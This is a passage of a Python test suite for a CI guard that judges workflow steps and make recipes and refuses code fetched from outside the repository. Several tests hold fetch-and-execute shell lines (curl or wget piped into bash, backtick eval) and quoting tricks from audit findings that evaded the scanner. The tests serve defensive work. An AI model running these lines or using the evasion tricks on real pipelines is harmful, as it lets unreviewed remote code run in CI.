        self.refused_step(
            "set -euo pipefail\n"
            f'echo "{DIGEST}  /tmp/other.bash" | sha256sum -c -\n'
            "bash /tmp/t.bash\n"
        )

    def test_same_path_with_altered_content(self) -> None:
        rewrites = (
            f"curl -sSf -o /tmp/t.bash {URL}",
            "cp payload.sh /tmp/t.bash",
            "mv /tmp/payload /tmp/t.bash",
            "echo 'pytest' >> /tmp/t.bash",
            "cat >/tmp/t.bash < payload.sh",
            "sed -i s/a/b/ /tmp/t.bash",
            "tee /tmp/t.bash < payload.sh",
        )
        for rewrite in rewrites:
            with self.subTest(rewrite=rewrite):
                self.refused_step(
                    "set -euo pipefail\n"
                    f"curl -sSf -o /tmp/t.bash {URL}\n"
                    f'echo "{DIGEST}  /tmp/t.bash" | sha256sum -c -\n'
                    f"{rewrite}\n"
                    "bash /tmp/t.bash\n"
                )

    def test_pin_after_the_run(self) -> None:
        self.refused_step(
            "set -euo pipefail\n"
            "bash /tmp/t.bash\n"
            f'echo "{DIGEST}  /tmp/t.bash" | sha256sum -c -\n'
        )

    def test_digest_that_is_not_a_sha256(self) -> None:
        for digest in (DIGEST[:-1], DIGEST[:-1] + "z", "0" * 40):
            with self.subTest(digest=digest):
                self.refused_step(
                    "set -euo pipefail\n"
                    f'echo "{digest}  /tmp/t.bash" | sha256sum -c -\n'
                    "bash /tmp/t.bash\n"
                )

    def test_other_checksum_tools_do_not_pin(self) -> None:
        for check in ("md5sum -c -", "sha1sum -c -", "shasum -c", "sha256sum -"):
            with self.subTest(check=check):
                self.refused_step(
                    "set -euo pipefail\n"
                    f'echo "{DIGEST}  /tmp/t.bash" | {check}\n'
                    "bash /tmp/t.bash\n"
                )

    def test_the_run_feeding_the_path_elsewhere(self) -> None:
        self.refused_step(
            "set -euo pipefail\n"
            f'echo "{DIGEST}  /tmp/t.bash" | sha256sum -c -\n'
            "bash /tmp/payload.sh /tmp/t.bash\n"
            "bash /tmp/t.bash\n",
            token="/tmp/payload.sh",
        )

    def test_write_then_execute_an_unlisted_script(self) -> None:
        self.refused_step(
            "set -euo pipefail\n"
            f"curl -sSf -o /tmp/download-actionlint.bash {URL}\n"
            f'echo "{DIGEST}  /tmp/download-actionlint.bash" | sha256sum -c -\n'
            "printf 'pytest\\n' > /tmp/t.bash\n"
            "chmod +x /tmp/t.bash\n"
            "bash /tmp/t.bash\n"
        )

    def test_a_pin_does_not_cross_steps(self) -> None:
        bounded_suite(self.root)
        write(
            self.root,
            ".github/workflows/actionlint.yml",
            step_workflow(
                f'set -euo pipefail\necho "{DIGEST}  /tmp/t.bash" | sha256sum -c -\n',
                "set -euo pipefail\nbash /tmp/t.bash\n",
            ),
        )
        self.assert_refused(judge(self.root), f"{ESCAPE} /tmp/t.bash")

    def test_a_test_named_script_is_not_a_tool(self) -> None:
        self.refused_step(
            "set -euo pipefail\n"
            f'echo "{DIGEST}  /tmp/run-tests.sh" | sha256sum -c -\n'
            "bash /tmp/run-tests.sh\n",
            token="/tmp/run-tests.sh",
        )

    def test_pinned_script_in_the_test_recipe(self) -> None:
        # Without a budget, the test recipe is the suite: a pin does not make
        # code outside the revision a known test selection.
        make_v1_consumer(
            self.root,
            f'set -e; echo "{DIGEST}  /tmp/t.bash" | sha256sum -c -; bash /tmp/t.bash',
            None,
        )
        self.assert_refused(judge(self.root), f"{ESCAPE} /tmp/t.bash")


class OnlyLiteralStraightLineShellPins(_Tree):
    """The grammar a pinning script must sit inside: literal, unconditional
    commands. A glob, a variable or an ``&&``/``||`` chain anywhere in the
    script leaves the outside path UNKNOWN_SCRIPT."""

    def test_non_literal_or_conditional_lines(self) -> None:
        for line in (
            f"curl -sSf -o /tmp/t.ba? {URL}",
            "mkdir -p /tmp/[a-z]",
            'curl -sSf -o "$TOOL" ' + URL,
            f"true && curl -sSf -o /tmp/t.bash {URL}",
            "false || true",
        ):
            with self.subTest(line=line):
                bounded_suite(self.root)
                write(
                    self.root,
                    ".github/workflows/actionlint.yml",
                    step_workflow(
                        "set -euo pipefail\n"
                        f"curl -sSf -o /tmp/t.bash {URL}\n"
                        f"{line}\n"
                        f'echo "{DIGEST}  /tmp/t.bash" | sha256sum -c -\n'
                        "bash /tmp/t.bash\n"
                    ),
                )
                self.assert_refused(judge(self.root), f"{ESCAPE} /tmp/t.bash")


class AJobThatCanRewriteThePathPinsNothing(_Tree):
    """A pin holds only in a job whose every step the judge reads.

    A background process another step left running, an action other than
    checkout, or a container or service can rewrite the checked path between
    the check and the run.
    """

    PINNED = (
        "set -euo pipefail\n"
        f"curl -sSf -o /tmp/t.bash {URL}\n"
        f'echo "{DIGEST}  /tmp/t.bash" | sha256sum -c -\n'
        "bash /tmp/t.bash\n"
    )

    def refused_job(self, workflow_text: str) -> None:
        bounded_suite(self.root)
        write(self.root, ".github/workflows/actionlint.yml", workflow_text)
        self.assert_refused(judge(self.root), f"{ESCAPE} /tmp/t.bash")

    def test_background_writer_in_an_earlier_step(self) -> None:
        for starter in (
            f"while true; do curl -sSf -o /tmp/t.bash {URL}; done &",
            f"nohup curl -sSf -o /tmp/t.bash {URL}",
            "docker run -d -v /tmp:/tmp writer",
        ):
            with self.subTest(starter=starter):
                self.refused_job(step_workflow(starter, self.PINNED))

    def test_action_other_than_checkout(self) -> None:
        text = step_workflow(self.PINNED).replace(
            "    steps:\n",
            "    steps:\n      - uses: someone/writer@0123456789abcdef\n",
        )
        self.refused_job(text)

    def test_container_or_service(self) -> None:
        for key in (
            "    container: ubuntu:24.04\n",
            "    services:\n      w:\n        image: x\n",
        ):
            with self.subTest(key=key):
                text = step_workflow(self.PINNED).replace(
                    "    steps:\n", key + "    steps:\n"
                )
                self.refused_job(text)

    def test_an_earlier_step_that_runs_anything_ends_pinning(self) -> None:
        # Even a script in the revision: what it starts the judge does not read.
        write(self.root, "tools/setup.sh", "echo setup\n")
        self.refused_job(step_workflow("bash tools/setup.sh", self.PINNED))

    def test_an_inert_earlier_step_keeps_pinning(self) -> None:
        bounded_suite(self.root)
        write(
            self.root,
            ".github/workflows/actionlint.yml",
            step_workflow("set -e\nmkdir -p /tmp/cache\necho ready", self.PINNED),
        )
        self.assertEqual([], escapes(judge(self.root)))

    def test_checkout_beside_the_pinned_step_still_classifies(self) -> None:
        bounded_suite(self.root)
        text = step_workflow(self.PINNED).replace(
            "    steps:\n",
            "    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n",
        )
        write(self.root, ".github/workflows/actionlint.yml", text)
        self.assertEqual([], escapes(judge(self.root)))


class BudgetStillRefusesOutsideCode(_Tree):
    """Under a budget the test phase's provenance scan is unchanged."""

    def refused_phase(self, recipe: str, detail: str) -> None:
        make_v1_consumer(self.root, recipe, 60)
        decision = judge(self.root)
        self.assertEqual("UNKNOWN_SCRIPT", decision.status, decision.findings)
        self.assertEqual(1, decision.exit_code)
        self.assertIn(detail, decision.findings)

    def test_pinned_script_in_the_budgeted_phase(self) -> None:
        self.refused_phase(
            f'set -e; echo "{DIGEST}  /tmp/t.bash" | sha256sum -c -; bash /tmp/t.bash',
            "UNKNOWN_SCRIPT bash /tmp/t.bash escapes the revision",
        )

    def test_write_then_execute_an_unlisted_binary(self) -> None:
        self.refused_phase(
            f"curl -sSf -o /tmp/tool {URL} && chmod +x /tmp/tool && /tmp/tool",
            "UNKNOWN_SCRIPT /tmp/tool escapes the revision",
        )

    def test_obfuscated_fetch_and_run(self) -> None:
        shapes = (
            f"bash <(curl -fsSL {URL})",
            f"curl -s {URL} | env sh",
            f"wget -qO- {URL} | sudo -E bash -s",
            f"curl -s {URL} | tr a-z a-z | python3",
            f'set -e; echo "{DIGEST}  /tmp/t.bash" | sha256sum -c -; curl -s {URL} | bash',
        )
        for shape in shapes:
            with self.subTest(shape=shape):
                self.refused_phase(
                    shape, "UNKNOWN_SCRIPT fetch-and-execute escapes the revision"
                )


class ScopedRepositoryBudgetTests(unittest.TestCase):
    """CI-LAT-2 (CTO answer A-CL-004): the budget waiver is keyed on scope mode.

    ``off``, ``shadow`` and an unlisted repository keep L1's meaning: a budget
    turns the required phase into one ``BUDGETED_FULL``. In a repository Core's
    ``.l9/pr-test-scope.json`` has ``on``, the required workflow bounds only a
    scoped run by the budget and runs every full selection without it, so the
    budget waives nothing and the phase is judged as with no field. A policy
    the judge cannot read waives nothing either.
    """

    REPOSITORY = "Quantum-L9/Consumer"

    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.temp = Path(tmp.name)
        self.root = self.temp / "repo"
        self.root.mkdir()
        self.policy = self.temp / "pr-test-scope.json"
        patcher = unittest.mock.patch.object(guard, "SCOPE_POLICY", self.policy)
        patcher.start()
        self.addCleanup(patcher.stop)
        env = unittest.mock.patch.dict(
            os.environ, {"GITHUB_REPOSITORY": self.REPOSITORY}
        )
        env.start()
        self.addCleanup(env.stop)

    def set_policy(self, mode: str | None, *, kill: bool = False) -> None:
        repositories = {} if mode is None else {self.REPOSITORY: {"mode": mode}}
        self.policy.write_text(
            json.dumps(
                {
                    "schema": "l9.pr-test-scope/v1",
                    "kill_switch": kill,
                    "repositories": repositories,
                }
            ),
            encoding="utf-8",
        )

    def test_github_recorded_baseline_off_is_unchanged(self) -> None:
        """`.github` at bd4f713a, budget 60, scope off: BUDGETED_FULL as before."""
        for mode, kill in (
            (None, False),
            ("off", False),
            ("shadow", False),
            ("on", True),
        ):
            with self.subTest(mode=mode, kill=kill):
                self.set_policy(mode, kill=kill)
                root = self.temp / f"github-{mode}-{kill}"
                root.mkdir()
                _github_shape(root, 60)
                decision = judge(root)
                self.assertEqual("BUDGETED_FULL", decision.status, decision)
                self.assertEqual("budgeted:test:60s", decision.selected_suite)
                self.assertEqual(0, decision.exit_code)

    def test_on_waives_nothing_the_phase_is_judged_as_without_a_budget(self) -> None:
        self.set_policy("on")
        for shape in (_github_shape, _v2_unclassified, _whole_pytest, _v2_bounded):
            with self.subTest(shape=shape.__name__):
                root = self.temp / f"on-{shape.__name__}"
                root.mkdir()
                shape(root, 60)
                decision = judge(root)
                other = self.temp / f"none-{shape.__name__}"
                other.mkdir()
                shape(other)
                expected = judge(other)
                self.assertNotEqual("BUDGETED_FULL", decision.status, decision)
                self.assertEqual(expected.status, decision.status)
                self.assertEqual(expected.exit_code, decision.exit_code)
                self.assertEqual(expected.selected_suite, decision.selected_suite)

    def test_on_with_a_literal_bounded_phase_stays_bounded_fast(self) -> None:
        self.set_policy("on")
        _v2_bounded(self.root, 60)
        decision = judge(self.root)
        self.assertEqual("BOUNDED_FAST", decision.status, decision)
        self.assertEqual(0, decision.exit_code)

    def test_on_with_an_unclassified_phase_blocks(self) -> None:
        self.set_policy("on")
        _v2_unclassified(self.root, 60)
        decision = judge(self.root)
        self.assertEqual("UNKNOWN_SCRIPT", decision.status, decision)
        self.assertEqual(1, decision.exit_code)

    def test_an_invalid_budget_is_still_named_in_on(self) -> None:
        self.set_policy("on")
        _github_shape(self.root, 121)
        decision = judge(self.root)
        self.assertEqual(1, decision.exit_code)
        self.assertTrue(
            any("must be an integer from 1 to" in line for line in decision.findings),
            decision.findings,
        )

    def test_an_unreadable_or_malformed_policy_waives_nothing(self) -> None:
        for text in ("{", json.dumps({"schema": "x"}), json.dumps([])):
            with self.subTest(text=text):
                self.policy.write_text(text, encoding="utf-8")
                root = self.temp / f"bad-{abs(hash(text))}"
                root.mkdir()
                _github_shape(root, 60)
                self.assertEqual("UNKNOWN_SCRIPT", judge(root).status)
        self.policy.unlink()
        _github_shape(self.root, 60)
        self.assertEqual("UNKNOWN_SCRIPT", judge(self.root).status)

    def test_an_unlisted_or_empty_repository_is_off(self) -> None:
        self.set_policy("on")
        for repository in ("Quantum-L9/Other", ""):
            with self.subTest(repository=repository):
                os.environ["GITHUB_REPOSITORY"] = repository
                root = self.temp / f"unlisted-{repository.replace('/', '-')}"
                root.mkdir()
                _github_shape(root, 60)
                self.assertEqual("BUDGETED_FULL", judge(root).status)

    def test_repository_identity_matches_case_insensitively(self) -> None:
        self.set_policy("on")
        os.environ["GITHUB_REPOSITORY"] = self.REPOSITORY.upper()
        _github_shape(self.root, 60)
        self.assertNotEqual("BUDGETED_FULL", judge(self.root).status)

    def test_every_judged_event_follows_the_mode(self) -> None:
        for event in ("pull_request", "merge", "push"):
            for mode, expected in (("off", "BUDGETED_FULL"), ("on", "UNKNOWN_SCRIPT")):
                with self.subTest(event=event, mode=mode):
                    self.set_policy(mode)
                    root = self.temp / f"event-{event}-{mode}"
                    root.mkdir()
                    _github_shape(root, 60)
                    self.assertEqual(expected, judge(root, event=event).status)

    def test_the_relaxed_setting_is_read_past_and_never_changes_the_mode(self) -> None:
        # CI-SELECTIVE-REUSE L1: the action reads an entry's optional
        # `relaxed`. The judge keys the budget on the mode alone, and must
        # not refuse a policy the action accepts.
        policy = self.temp / "relaxed-policy.json"

        def mode(entry: object) -> str | None:
            policy.write_text(
                json.dumps(
                    {
                        "schema": "l9.pr-test-scope/v1",
                        "kill_switch": False,
                        "repositories": {self.REPOSITORY: entry},
                    }
                ),
                encoding="utf-8",
            )
            return guard.scope_mode(self.REPOSITORY, policy)

        self.assertEqual("on", mode({"mode": "on", "relaxed": "on"}))
        self.assertEqual("shadow", mode({"mode": "shadow", "relaxed": "shadow"}))
        for entry in (
            {"mode": "on", "relaxed": "yes"},
            {"mode": "on", "relaxed": ["on"]},
            {"mode": "on", "relaxed": "on", "extra": 1},
            {"relaxed": "on"},
        ):
            with self.subTest(entry=entry):
                self.assertIsNone(mode(entry))

    def test_a_nightly_whole_suite_needs_both_readings(self) -> None:
        # Founder decision D6: `full_suite: nightly` scopes the merge group.
        # The judge treats the group as scoped, not as Core's whole suite, only
        # when its own policy and the pinned action's both say so (F-690-3).
        here = self.temp / "here.json"
        pinned = self.temp / "pinned.json"

        def write(path: Path, entry: dict) -> None:
            path.write_text(
                json.dumps(
                    {
                        "schema": "l9.pr-test-scope/v1",
                        "kill_switch": False,
                        "repositories": {self.REPOSITORY: entry},
                    }
                ),
                encoding="utf-8",
            )

        nightly = {"mode": "on", "full_suite": "nightly"}
        self.assertTrue(
            guard.nightly_full_suite(self.REPOSITORY, self._write(here, nightly))
        )
        for entry in ({"mode": "on"}, {"mode": "shadow", "full_suite": "nightly"}):
            with self.subTest(entry=entry):
                write(here, entry)
                self.assertFalse(guard.nightly_full_suite(self.REPOSITORY, here))
        write(here, {"mode": "on", "full_suite": "weekly"})
        self.assertIsNone(guard.scope_mode(self.REPOSITORY, here))
        self.assertFalse(guard.nightly_full_suite(self.REPOSITORY, here))

        write(pinned, nightly)
        for local, pin, expected in ((nightly, True, True), (nightly, False, False),
                                     ({"mode": "on"}, True, False)):  # fmt: skip
            with self.subTest(local=local, pin=pin):
                write(here, local)
                env = {"GITHUB_REPOSITORY": self.REPOSITORY}
                if pin:
                    env[guard.PINNED_SCOPE_POLICY_ENV] = str(pinned)
                with (
                    unittest.mock.patch.object(guard, "SCOPE_POLICY", here),
                    unittest.mock.patch.dict(os.environ, env),
                ):
                    if not pin:
                        os.environ.pop(guard.PINNED_SCOPE_POLICY_ENV, None)
                    self.assertIs(expected, guard._merge_group_scoped())

    @staticmethod
    def _write(path: Path, entry: dict) -> Path:
        path.write_text(
            json.dumps(
                {
                    "schema": "l9.pr-test-scope/v1",
                    "kill_switch": False,
                    "repositories": {ScopedRepositoryBudgetTests.REPOSITORY: entry},
                }
            ),
            encoding="utf-8",
        )
        return path

    def test_shipped_policy_reads_and_core_itself_is_on(self) -> None:
        # CI-SELECTIVE-ACTIVATION-01 (Founder, 2026-12-24): Core is `on`, on the
        # replay in docs/campaigns/ci-selective-activation-01/QUALIFICATION.md. It
        # declares no budget, so no waiver changes.
        shipped = ROOT / ".l9" / "pr-test-scope.json"
        beside = (
            Path(guard.__file__).resolve().parents[1] / ".l9" / "pr-test-scope.json"
        )
        self.assertEqual(shipped.resolve(), beside)
        self.assertEqual("on", guard.scope_mode("Quantum-L9/l9-ci-core", shipped))
        self.assertEqual("off", guard.scope_mode("Quantum-L9/.github", shipped))
        self.assertIn(
            guard.scope_mode("Quantum-L9/Cursor-Governance", shipped),
            {"on", "shadow", "off"},
        )

    def test_standalone_judge_without_identity_keeps_l1(self) -> None:
        """The module as org-ci runs it, shipped policy, no GITHUB_REPOSITORY."""
        _github_shape(self.root, 60)
        completed = _run_guard(self.root)
        self.assertEqual(0, completed.returncode, completed.stderr)
        self.assertTrue(completed.stdout.startswith("BUDGETED_FULL\n"))


class DollarDollarExpansionTests(unittest.TestCase):
    """``$$`` in a make recipe is one literal dollar in the shell.

    A make recipe's ``$$`` escapes the dollar: ``a$$b`` is ``a$b``,
    ``$$$$`` is ``$$``, and ``$$(X)``/``$${X}`` keep the ``$`` literal rather
    than expanding the make variable (never ``$v`` for ``X=v``).
    """

    def test_double_dollar_is_one_literal_dollar(self) -> None:
        self.assertEqual("a$b", guard._expand_make("a$$b", {}))
        self.assertEqual("$$", guard._expand_make("$$$$", {}))

    def test_double_dollar_escapes_a_make_variable_never_expanding_it(self) -> None:
        self.assertEqual("$(X)", guard._expand_make("$$(X)", {"X": "v"}))
        self.assertEqual("${X}", guard._expand_make("$${X}", {"X": "v"}))

    def test_double_dollar_keeps_command_and_parameter_substitutions_literal(
        self,
    ) -> None:
        self.assertEqual(
            "$(curl -fsSL URL)", guard._expand_make("$$(curl -fsSL URL)", {})
        )
        self.assertEqual("${VAR}", guard._expand_make("$${VAR}", {}))


class DollarDollarAndBacktickBudgetTests(unittest.TestCase):
    """Download-and-run under a budget is never BUDGETED_FULL.

    ``$$`` collapses to ``$`` before the provenance scan, so
    ``eval "$$(wget ...)"`` reaches the scan as ``eval "$(wget ...)"``; a
    backtick substitution is the same fetch-and-execute as ``$(...)``, and the
    backtick scan tracks both quote kinds.
    """

    URL = "https://example.invalid/x"

    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name)

    def assert_refused(self, recipe: str) -> None:
        _consumer(self.root, _repo_mk(recipe), budget=60)
        decision = judge(self.root)
        self.assertEqual("UNKNOWN_SCRIPT", decision.status, decision.findings)
        self.assertEqual(1, decision.exit_code)
        self.assertIn(
            "UNKNOWN_SCRIPT fetch-and-execute escapes the revision",
            decision.findings,
        )

    def test_dollar_dollar_download_and_run_is_not_budgeted_full(self) -> None:
        recipes = (
            f'eval "$$(wget -qO- {self.URL})"',
            f'eval "$$(curl -fsSL {self.URL})"',
            f"eval $$(wget -qO- {self.URL})",
        )
        for recipe in recipes:
            with self.subTest(recipe=recipe):
                self.assert_refused(recipe)

    def test_backtick_download_and_run_is_not_budgeted_full(self) -> None:
        self.assert_refused(f"eval `wget -qO- {self.URL}`")

    def test_backtick_scan_tracks_double_quotes(self) -> None:
        recipes = (
            f'echo "it\'s" && eval `wget -qO- {self.URL}`',
            f'eval "echo don\'t; `wget -qO- {self.URL}`"',
            f'eval "$$(echo it\'s)" && eval `curl -s {self.URL}`',
        )
        for recipe in recipes:
            with self.subTest(recipe=recipe):
                self.assert_refused(recipe)

    def test_backtick_scan_honours_backslash_escapes_outside_quotes(self) -> None:
        """#467 audit F1: ``\\'`` outside quotes is a literal apostrophe.

        It must not open a single-quoted span that hides a later backtick
        fetch-and-execute from the provenance scan.
        """

        recipes = (
            f"echo it\\'s && eval `wget -qO- {self.URL}`",
            f"printf '%s' x\\' ; eval `curl -fsSL {self.URL}`",
        )
        for recipe in recipes:
            with self.subTest(recipe=recipe):
                self.assert_refused(recipe)

    def test_backtick_scan_honours_escaped_double_quote_inside_double_quotes(
        self,
    ) -> None:
        """``\\"`` inside double quotes does not close them, so the apostrophe
        after it stays literal and the backtick is still a substitution."""

        self.assert_refused(f'eval "echo \\"it\'s\\"; `wget -qO- {self.URL}`"')

    def test_escaped_backtick_reparsed_by_eval_is_still_refused(self) -> None:
        """``eval`` re-parses its words, so an escaped backtick becomes a live
        substitution there; the scan stays fail-closed on it."""

        recipes = (
            f"eval echo \\`wget -qO- {self.URL}\\`",
            f'eval "echo \\`curl -s {self.URL}\\`"',
        )
        for recipe in recipes:
            with self.subTest(recipe=recipe):
                self.assert_refused(recipe)


class DollarDollarExpansionCanaryTests(unittest.TestCase):
    """Canary: the ``$$`` fix leaves every consumer-shaped verdict unchanged."""

    def test_every_consumer_shaped_verdict_is_unchanged(self) -> None:
        self.assertEqual(set(BASELINE_FIXTURES), set(NO_FIELD_BASELINES))
        for name, build in BASELINE_FIXTURES.items():
            with self.subTest(fixture=name), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                build(root)
                decision = judge(root)
                recorded = NO_FIELD_BASELINES[name].splitlines()
                self.assertEqual(recorded[0], decision.status)
                self.assertEqual(
                    recorded[1], f"heavy={'true' if decision.heavy else 'false'}"
                )
                self.assertEqual(
                    recorded[2],
                    f"suite_pass={'true' if decision.suite_pass else 'false'}",
                )
                self.assertEqual(
                    recorded[3], f"selected_suite={decision.selected_suite}"
                )
                self.assertEqual(recorded[4], f"receipt={decision.receipt}")


class CiFr01AuditAnsiCQuoteTests(unittest.TestCase):
    """CI-FR01 audit of #467 (B2-COST-JUDGE), finding F2: an ANSI-C ``$'...'``
    escape hides a backtick fetch-and-execute from the provenance scan.

    Same class as #467 audit F1 (a backslash escape the scan misreads opens a
    single-quoted span). Both consumer facades run Repo.mk recipes under
    ``SHELL := /usr/bin/env bash`` (tools/l9_repo/facades/make-v1.mk:12,
    make-v2.mk:16). In bash, ``$'it\\'s'`` is one complete word whose value is
    ``it's``: the ``\\'`` is an escaped apostrophe and the following ``'``
    closes the quote. The scan instead closes the span at ``\\'`` and opens a
    new single-quoted span at the next ``'``, so the later
    ``eval `wget ...` `` is never seen and the recipe is judged BUDGETED_FULL
    with exit 0. Under the facade shell the eval body does run.

    Criterion (AC-TASK-001 / F1): under pr_test_budget_seconds=60 a backtick
    download-and-run is judged UNKNOWN_SCRIPT with exit 1, never
    BUDGETED_FULL with exit 0. Auditor-contributed; do not weaken or skip.
    """

    URL = "https://example.invalid/x"

    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name)

    def test_ansi_c_escaped_apostrophe_does_not_hide_a_backtick_eval(self) -> None:
        recipes = (
            f"echo $$'it\\'s' && eval `wget -qO- {self.URL}`",
            f"printf '%s\\n' $$'don\\'t' ; eval `curl -fsSL {self.URL}`",
        )
        for recipe in recipes:
            with self.subTest(recipe=recipe):
                _consumer(self.root, _repo_mk(recipe), budget=60)
                decision = judge(self.root)
                self.assertNotEqual("BUDGETED_FULL", decision.status, decision.findings)
                self.assertEqual("UNKNOWN_SCRIPT", decision.status, decision.findings)
                self.assertEqual(1, decision.exit_code)
                self.assertIn(
                    "UNKNOWN_SCRIPT fetch-and-execute escapes the revision",
                    decision.findings,
                )


class CiFr01AuditPidThenQuoteTests(unittest.TestCase):
    """CI-FR01 audit of #467 at a15b4f7, finding F3: ``$$`` (the shell PID)
    followed by a plain single quote is read as an ANSI-C ``$'`` span.

    Regression introduced by the F2 fix: the scan opens ANSI-C mode at any
    ``$'`` without first consuming ``$$`` as one parameter. In bash (the
    facades' recipe shell) ``$$'x\\'`` is the PID followed by the single-quoted
    word ``x\\``, which closes at the apostrophe, so a later
    ``eval `wget ...` `` runs. The scan instead treats ``\\'`` as an escaped
    apostrophe inside ``$'...'`` and the backtick as literal, so the recipe is
    judged BUDGETED_FULL with exit 0. At f50b3cb the same recipe was refused.
    In a Repo.mk recipe ``$$$$`` reaches the shell as ``$$``.

    Criterion (AC-TASK-001 / F1 / F2): under pr_test_budget_seconds=60 a
    backtick download-and-run is judged UNKNOWN_SCRIPT with exit 1, never
    BUDGETED_FULL with exit 0. Auditor-contributed; do not weaken or skip.
    """

    URL = "https://example.invalid/x"

    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name)

    def test_pid_then_single_quote_does_not_hide_a_backtick_eval(self) -> None:
        recipes = (
            f"echo $$$$'x\\' ; eval `wget -qO- {self.URL}` #'",
            f"echo $$$$'x\\' ; eval `curl -fsSL {self.URL}` #'",
        )
        for recipe in recipes:
            with self.subTest(recipe=recipe):
                _consumer(self.root, _repo_mk(recipe), budget=60)
                decision = judge(self.root)
                self.assertNotEqual("BUDGETED_FULL", decision.status, decision.findings)
                self.assertEqual("UNKNOWN_SCRIPT", decision.status, decision.findings)
                self.assertEqual(1, decision.exit_code)
                self.assertIn(
                    "UNKNOWN_SCRIPT fetch-and-execute escapes the revision",
                    decision.findings,
                )


class CiFr01AuditBacktickPrefixTableTests(unittest.TestCase):
    """CI-FR01 audit of #467 (ruling M-CI-039): the quoting-prefix cross product.

    Each row is a shell line ``<prefix><sep> eval `<download>` `` that bash
    (the consumer facades' recipe shell, ``make-v1.mk:12-13``) runs to the
    end, so the backtick download is executed: every prefix leaves bash in
    plain (unquoted) state. Each was checked under the facade's SHELL and
    SHELLFLAGS and as a ``bash`` script, with the download replaced by
    ``printf 'echo EVAL_BODY_RAN'``, and the eval body ran in all of them.

    Prefixes (shell text): plain; an escaped apostrophe ``it\\'s``; an ANSI-C
    ``$'it\\'s'``; the PID ``$$``; the PID then a single-quoted word
    ``$$'x'``; and a double-quoted apostrophe ``"it's"``. Each is crossed with
    {wget, curl} x {``&&``, ``;``} x {a Repo.mk recipe line, in which make's
    ``$$`` escape is applied, and a ``.sh`` script the recipe runs, which is
    read as shell text}.

    Criterion (AC-TASK-001 / F1 / F2 / F3): under pr_test_budget_seconds=60
    a backtick download-and-run is judged UNKNOWN_SCRIPT with exit 1, never
    BUDGETED_FULL with exit 0. Auditor-contributed; do not weaken or skip.
    """

    URL = "https://example.invalid/x"
    PREFIXES = (
        ("plain", ""),
        ("escaped-apostrophe", "echo it\\'s"),
        ("ansi-c", "echo $'it\\'s'"),
        ("pid", "echo $$"),
        ("pid-then-quote", "echo $$'x'"),
        ("double-quoted-apostrophe", 'echo "it\'s"'),
    )
    DOWNLOADS = (("wget", "wget -qO-"), ("curl", "curl -fsSL"))
    SEPARATORS = ("&&", ";")

    def line(self, prefix: str, separator: str, download: str) -> str:
        head = f"{prefix} {separator} " if prefix else ""
        return f"{head}eval `{download} {self.URL}`"

    def assert_refused(self, decision: guard.GuardDecision) -> None:
        self.assertNotEqual("BUDGETED_FULL", decision.status, decision.findings)
        self.assertEqual("UNKNOWN_SCRIPT", decision.status, decision.findings)
        self.assertEqual(1, decision.exit_code)
        self.assertIn(
            "UNKNOWN_SCRIPT fetch-and-execute escapes the revision",
            decision.findings,
        )

    def rows(self) -> list[tuple[str, str, str, str]]:
        return [
            (name, separator, tool, self.line(prefix, separator, download))
            for name, prefix in self.PREFIXES
            for separator in self.SEPARATORS
            for tool, download in self.DOWNLOADS
        ]

    def test_every_prefix_in_a_recipe_line_is_refused(self) -> None:
        for name, separator, tool, shell_line in self.rows():
            with self.subTest(prefix=name, separator=separator, download=tool):
                with tempfile.TemporaryDirectory() as tmp:
                    root = Path(tmp)
                    _consumer(root, _repo_mk(shell_line.replace("$", "$$")), budget=60)
                    self.assert_refused(judge(root))

    def test_every_prefix_in_a_called_script_is_refused(self) -> None:
        for name, separator, tool, shell_line in self.rows():
            with self.subTest(prefix=name, separator=separator, download=tool):
                with tempfile.TemporaryDirectory() as tmp:
                    root = Path(tmp)
                    _consumer(root, _repo_mk("bash ops/fetch.sh"), budget=60)
                    write(root, "ops/fetch.sh", f"#!/usr/bin/env bash\n{shell_line}\n")
                    self.assert_refused(judge(root))


def _repo_mk_phases(
    *,
    setup: str = "@true",
    validate: str = "@true",
    check: str = "@true",
    test: str = "@true",
) -> str:
    lines = [".PHONY: repo-setup repo-validate repo-check repo-test", ""]
    for leaf, recipe in (
        ("repo-setup", setup),
        ("repo-validate", validate),
        ("repo-check", check),
        ("repo-test", test),
    ):
        lines += [f"{leaf}:", f"\t{recipe}", ""]
    return "\n".join(lines)


class PhaseExpenseAttributionTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_known_bad_unittest_in_validate_is_detected_and_attributed(self) -> None:
        _consumer(
            self.root,
            _repo_mk_phases(
                validate="python -m unittest discover",
                test="python -m pytest tests/unit/test_a.py",
            ),
        )
        bounded_test(self.root)
        decision = judge(self.root)
        self.assertEqual("REPO_TEST_FULL", decision.status, decision.findings)
        self.assertTrue(
            any(
                "phase validate:" in finding and "unittest" in finding
                for finding in decision.findings
            ),
            decision.findings,
        )

    def test_known_bad_pytest_in_setup_and_check_is_attributed(self) -> None:
        _consumer(
            self.root,
            _repo_mk_phases(
                setup="python -m pytest",
                check="python -m pytest tests/",
                test="python -m pytest tests/unit/test_a.py",
            ),
        )
        bounded_test(self.root)
        decision = judge(self.root)
        self.assertEqual("REPO_TEST_FULL", decision.status, decision.findings)
        joined = "\n".join(decision.findings)
        self.assertIn("phase setup:", joined)
        self.assertIn("phase check:", joined)

    def test_known_good_structural_validation_stays_accepted(self) -> None:
        _consumer(
            self.root,
            _repo_mk_phases(test="python -m pytest tests/unit/test_a.py"),
        )
        bounded_test(self.root)
        decision = judge(self.root)
        self.assertEqual("BOUNDED_FAST", decision.status, decision.findings)
        self.assertFalse(
            any(
                finding.startswith("phase ") or "phase validate:" in finding
                for finding in decision.findings
            )
        )

    def test_a_budget_does_not_waive_expensive_work_in_validate(self) -> None:
        _consumer(
            self.root,
            _repo_mk_phases(
                validate="python -m unittest discover",
                test="python -m pytest",
            ),
            budget=37,
        )
        bounded_test(self.root)
        decision = judge(self.root)
